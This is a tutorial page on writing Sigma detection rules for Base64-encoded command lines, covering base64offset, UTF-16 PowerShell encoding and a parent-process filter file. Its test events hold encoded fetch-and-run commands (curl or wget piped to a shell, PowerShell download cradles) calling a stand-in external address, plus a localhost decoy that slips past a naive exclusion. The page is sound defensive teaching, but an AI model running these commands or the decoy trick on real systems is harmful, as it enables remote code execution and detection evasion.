---
icon: hunt
title: Base64-encoded commands
description: Match URLs inside encoded commands, and exclude safe ones without leaving a gap.
badges: ["base64", "base64offset", "wide", "filters"]
---

Attackers rarely type a download URL in plain text on a command line. They encode the command in Base64 first, because the encoded string contains no `http://` for a detection to find and it survives quoting in shells, scheduled tasks and registry values. A rule that looks for URLs in command lines therefore misses the commands it was written for. ATT&CK files this under [T1027 Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/).

Decoding every command line at search time is expensive, and most SIEMs cannot do it inside a detection at all. The practical alternative is to search for the encoded form of the string you care about. This page explains how Base64 works, fixes a broken rule with `base64offset`, adds PowerShell's UTF-16 twist, and excludes a noisy monitoring agent with a shared [filter file](/docs/pipelines/filters).

## How Base64 works

Base64 exists so that arbitrary bytes can travel through systems that only expect printable text. It takes the input three bytes at a time, which is 24 bits, and splits those bits into four groups of six. Each six-bit group is a number from 0 to 63, and each number maps to one character from the alphabet `A-Z`, `a-z`, `0-9`, `+` and `/`.

Here is that process for the first three letters of `http`.

| Step | `h` | `t` | `t` |
| --- | --- | --- | --- |
| ASCII byte | `0x68` | `0x74` | `0x74` |
| Bits | `01101000` | `01110100` | `01110100` |

Joined together, the 24 bits are `011010 000111 010001 110100`. Those four groups are 26, 7, 17 and 52, which are the characters `a`, `H`, `R` and `0`. The fourth letter, `p`, starts a new group of three, and because nothing follows it the encoder pads the output with `=`. The full result is `aHR0cA==`, and you can check it yourself with `echo -n http | base64`.

The explorer below does the same work for any short value. Hover a character, a byte or a group to trace its bits from one row to the next, and type your own value to see how it encodes.

<Base64Explorer text="http" :offsets="false" />

Two facts fall out of this, and the rest of the page depends on both. First, the encoded text shares no characters with the original, so `contains: 'http'` can never match it. Second, each output character depends on bits from neighbouring input bytes, so the encoding of a word changes depending on what comes before it.

## The naive rule

The rule below looks for URLs on Linux command lines. The test events are real patterns in which a script is decoded and piped straight into a shell. Three of them should alert and one should not, and the completion bar shows how many behave as expected.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Only the harmless event passes, and it passes for the wrong reason. The rule matches nothing because none of the command lines contain the literal text `http://`. Before reading on, try to fix the rule in the editor above. Add `|base64` between `CommandLine` and `|contains` and watch the completion bar.

## `base64` versus `base64offset`

The `base64` modifier encodes the whole value once, padding included, so `http://` becomes `aHR0cDovLw==`. That string only appears in an event whose encoded text is exactly `http://` and nothing else. Even the Python event, where the URL starts at byte zero, encodes to `aHR0cDovLzIw...`, because the characters after `aHR0cDov` already mix in bits from the address that follows. The edit you just made still matches nothing.

The `curl` and `wget` events have a second problem. Their URL follows a command name, so its bytes land in a different position within each group of three and produce entirely different characters. The table shows the three forms that `http://` can take, depending on how many bytes come before it.

| Bytes before `http://` | Example command | What `http://` becomes |
| --- | --- | --- |
| A multiple of 3 | `http://203.0.113.7/z` | `aHR0cDovL` |
| One more than a multiple of 3 | `wget -qO- https://...` (10 bytes) | `h0dHA6Ly`, or `h0dHBzOi8v` for https |
| Two more than a multiple of 3 | `curl -s http://...` (8 bytes) | `odHRwOi8v` |

Move `http://` along by one or two bytes in the explorer and watch the bottom row change completely. The dashed characters at each end mix in bits from the neighbouring bytes, and the solid ones in the middle are the fragment that `base64offset` searches for.

<Base64Explorer text="http://" :offset="1" />

The first and last characters of each form also mix in bits from the neighbouring bytes, so they cannot be part of the search. The `base64offset` modifier generates all three forms and trims those unstable edges, which leaves only the characters that are always the same. Change `|base64` to `|base64offset` in the editor above and all four events behave as expected. The fixed rule is below for reference.

```sigma live targets="splunk,esql,kusto@microsoft_xdr" focus="7-10"
title: URL hidden in Base64
logsource:
  product: linux
  category: process_creation
detection:
  selection:
    CommandLine|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: selection
level: medium
```
```json events
[
  {"_expect": true, "_note": "offset 2", "CommandLine": "echo Y3VybCAtcyBodHRwOi8vMjAzLjAuMTEzLjcveC5zaCB8IHNo | base64 -d | sh"},
  {"_expect": true, "_note": "offset 1", "CommandLine": "echo d2dldCAtcU8tIGh0dHBzOi8vMjAzLjAuMTEzLjcveSB8IGJhc2g= | base64 -d | bash"},
  {"_expect": true, "_note": "offset 0", "CommandLine": "python3 -c \"import base64,urllib.request;urllib.request.urlopen(base64.b64decode('aHR0cDovLzIwMy4wLjExMy43L3o=').decode())\""},
  {"_expect": false, "_note": "no URL", "CommandLine": "echo dXB0aW1l | base64 -d | sh"}
]
```

Look at the converted query. Two values in the rule became six wildcard patterns, one per offset per value. Writing them by hand is possible, but it is easy to get one wrong or to forget an offset, and that mistake never shows up as an error. The rule just misses a third of the attacks.

> [!TIP] Use `base64` only for values that start the encoded text
> The plain `base64` modifier is right when the value is always at the start of the encoded text, such as a fixed file header or a known script prefix. For a URL or a keyword that could appear anywhere in a script, use `base64offset` with `contains`.

## PowerShell and UTF-16

PowerShell's [`-EncodedCommand`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh) switch takes Base64, but of the command in UTF-16LE rather than ASCII. Every character becomes two bytes, with a zero byte after each ASCII letter, so the Base64 of `http://` looks different again. The `wide` modifier converts the value to UTF-16LE before `base64offset` encodes it, and the two modifiers together cover every offset of the PowerShell form.

> [!FIELD] Microsoft Security Intelligence, 2022
> Microsoft's [Emotet entry](https://www.microsoft.com/en-us/wdsi/threats/malware-encyclopedia-description?Name=Trojan%3AWin32%2FEmotet) describes the delivery chain that made this pattern famous: a macro in a Word document generates a PowerShell script that runs a Base64-encoded command to download the payload. Rules that read only plain-text URLs saw a PowerShell process with a long random-looking argument and nothing else.

The switch itself is also easy to disguise. The documentation lists `-e` and `-ec` as aliases, attackers also use shortened forms such as `-enc`, and that is why the SigmaHQ rule [Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml) lists five spellings. Matching the encoded content, as the rule below does, sidesteps that question entirely.

This rule also needs an exclusion. A monitoring agent on these hosts calls `http://127.0.0.1` every few minutes with an encoded command, and the team wants those calls out of the alert queue. The first attempt filters on the local URL, which is the obvious thing to try.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="15-19"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  filter_local:
    CommandLine|wide|base64offset|contains:
      - 'http://localhost'
      - 'http://127.0.0.1'
  condition: all of selection_* and not filter_local
level: high
```
```json events
[
  {"_expect": true, "_note": "download cradle", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "https download", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "health check", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "localhost decoy", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```

The rule catches both downloads and ignores the health check, but the last test fails. That command first requests `http://127.0.0.1/` and then downloads and runs a script from an external address. Because it contains a local URL, `filter_local` removes it, and the real download goes unreported.

The problem is that `filter_local` trusts text the attacker writes. Anyone who reads the rule, or guesses at it, can add a harmless local request to their command and walk past the detection. Before reading on, try to fix it in the editor. The health check comes from a specific parent process, and the decoy does not.

## Excluding health checks

The safer exclusion depends on something the attacker does not control. Here that is the parent process: the health check always runs under `monitor-agent.exe`, and the decoy runs under `cmd.exe`. Requiring both the parent and the local URL keeps the health check out while the decoy still alerts.

That exclusion could go back into the rule, but it does not belong there. The monitoring agent is a fact about this environment, not about the attack. It will trip other PowerShell rules too, and a copy of the same exclusion in every rule drifts as soon as someone edits one and forgets the others. It also makes the rule harder to share, because the next team has no monitoring agent at that path.

A [Sigma filter](https://sigmahq.io/docs/meta/filters.html) solves both problems. It is a separate file that names the rules it applies to by `id`, matches on the same [log source](/docs/sources), and adds its condition to each of them at conversion time. The detection rule goes back to describing the attack, and the environment-specific exclusion lives in one place that a reviewer can find.

```sigma live targets="splunk,kusto@microsoft_xdr,esql@ecs_windows" focus="2"
title: Encoded PowerShell fetches a URL
id: 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
  selection_url:
    CommandLine|wide|base64offset|contains:
      - 'http://'
      - 'https://'
  condition: all of selection_*
level: high
```
```json events
[
  {"_expect": true, "_note": "download cradle", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYQAuAHAAcwAxACcAKQA="},
  {"_expect": true, "_note": "https download", "Image": "C:\\Program Files\\PowerShell\\7\\pwsh.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "pwsh -enc JAB1AD0AJwBoAHQAdABwAHMAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA3AC8AYgAnADsAaQB3AHIAIAAkAHUAIAAtAE8AdQB0AEYAaQBsAGUAIAAkAGUAbgB2ADoAVABFAE0AUABcAGIALgBlAHgAZQA="},
  {"_expect": false, "_note": "health check", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Contoso\\Monitor\\monitor-agent.exe", "CommandLine": "powershell -enc SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADIANwAuADAALgAwAC4AMQA6ADgAMAA4ADAALwBoAGUAYQBsAHQAaAAgAC0AVQBzAGUAQgBhAHMAaQBjAFAAYQByAHMAaQBuAGcA"},
  {"_expect": false, "_note": "no URL", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\explorer.exe", "CommandLine": "powershell -enc RwBlAHQALQBQAHIAbwBjAGUAcwBzACAAfAAgAFMAbwByAHQALQBPAGIAagBlAGMAdAAgAEMAUABVACAALQBEAGUAcwBjAGUAbgBkAGkAbgBnAA=="},
  {"_expect": true, "_note": "localhost decoy", "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "powershell -enc aQB3AHIAIABoAHQAdABwADoALwAvADEAMgA3AC4AMAAuADAALgAxAC8AIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnADsAIABJAEUAWAAgACgAaQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANwAvAGMAIAAtAFUAcwBlAEIAYQBzAGkAYwBQAGEAcgBzAGkAbgBnACkALgBDAG8AbgB0AGUAbgB0AA=="}
]
```
```yaml filter focus="6-12"
title: Contoso monitoring agent health checks
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 0f6e7d33-6b0e-4c5e-9a57-3f1d2c8b9a10 # Encoded PowerShell fetches a URL
    - 3b6ab547-8ec2-4991-b9d2-2b06702a48d7 # PowerShell download cradle
  selection:
    ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
  condition: not selection
```

All five events now behave as expected. Open the filter tab and look at the converted query: the filter became a `NOT (...)` clause on the end of the rule's query, exactly as if you had written it inline. The decoy still contains a local URL, but it comes from `cmd.exe`, so the filter does not apply. An attacker who wanted the exclusion would have to run their command as the monitoring agent, which is a much higher bar than adding a few characters.

The `rules:` list is what makes this scale. When the agent starts tripping a third rule, you add one ID to the filter and every listed rule picks up the exclusion on the next conversion. With the CLI, pass the filter alongside the rules with `sigma convert -t splunk --filter filters/ rules/`.

> [!WARNING] Filters on content are a promise to the attacker
> Every exclusion tells an attacker what to include to stay hidden. Before you filter on a command line, a URL or a file name, ask whether the attacker can write that value. If they can, pair it with a condition they cannot easily change, such as the parent process, the user or the code signer.

## Logging the decoded script

Matching encoded text is a workaround for a missing log. When [script block logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows) is turned on, PowerShell 5 and later write the decoded script to event 4104 in the PowerShell Operational log. Rules on that log can then match plain text, such as SigmaHQ's [Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml), and they see every layer of [obfuscation](/docs/deeper/obfuscation) the script peels off.

> [!FIELD] Mandiant, 2016
> Matthew Dunwoody's [Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility) pointed out that script block logging records de-obfuscated code as it runs, including commands passed with `-EncodedCommand` and code hidden with XOR or Base64. Ten years on, it is still the cheapest way to see what an encoded command did.

Keep the process creation rule as well. Full script block logging needs a Group Policy or registry setting that many fleets never apply, attackers who gain administrator rights can turn it off, and the `-enc` command line is often the first event an analyst sees.

## Why keep it in Sigma

The final rule is 16 lines of YAML and the filter is 13, and every line says what it means. The queries it becomes are a different matter. The table shows the length of the converted query on each platform.

| Platform | Query length | Encoded fragments |
| --- | --- | --- |
| Splunk SPL | 542 characters | 9 |
| Microsoft Defender KQL | 761 characters | 9 |
| Elastic ES\|QL | 792 characters | 9 |
| Elastic EQL | 563 characters | 9 |
| SQLite | 791 characters | 9 |

Nobody can review the [SPL](/docs/splunk) version by reading it. A change to the exclusion shows up in a pull request as one encoded fragment replacing another, and a reviewer has no way to tell `http://127.0.0.1` from `http://127.0.0.2` without decoding it. In the Sigma filter the same change is a readable diff on a single line.

```diff [filters/contoso-monitor.yml]
   selection:
     ParentImage: 'C:\Program Files\Contoso\Monitor\monitor-agent.exe'
-    CommandLine|wide|base64offset|contains: 'http://127.0.0.1'
+    CommandLine|wide|base64offset|contains: 'http://127.0.0.1:8080/health'
```

Storing the rule in Sigma also keeps the encoding correct. The modifiers generate every offset for every value, so a new URL in the list cannot be added with two of its three forms. The same file converts for each SIEM you run, and the test events above travel with it, so a change that breaks the decoy case fails in review rather than in production.

## Other encoding modifiers

| Modifier | What it handles | Typical use |
| --- | --- | --- |
| `base64offset` | Base64 at any alignment | Encoded scripts, `-EncodedCommand`, `FromBase64String` arguments |
| `wide` | UTF-16LE, before any other encoding | PowerShell, Windows registry values, .NET strings |
| `utf16be`, `utf16` | Big-endian UTF-16, or UTF-16 with a byte-order mark | Less common payloads and files |
| `windash` | `-`, `/` and the Unicode dash characters | Switches such as `-enc` and `/enc` |
| `re` | A regular expression | Patterns that encoding modifiers cannot express |

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [SigmaHQ: Filters](https://sigmahq.io/docs/meta/filters.html)
- [PowerShell: about_PowerShell_exe and -EncodedCommand](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_powershell_exe)
- [PowerShell: about_Logging_Windows](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- [PowerShell: about_Pwsh](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_pwsh)
- [Microsoft Security Intelligence: Trojan:Win32/Emotet](https://www.microsoft.com/en-us/wdsi/threats/malware-encyclopedia-description?Name=Trojan%3AWin32%2FEmotet)
- [Mandiant: Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility)
- [SigmaHQ: Suspicious Execution of Powershell with Base64](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_encode.yml)
- [SigmaHQ: Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml)
- [ATT&CK T1027: Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/)
- [ATT&CK T1059.001: PowerShell](https://attack.mitre.org/techniques/T1059/001/)
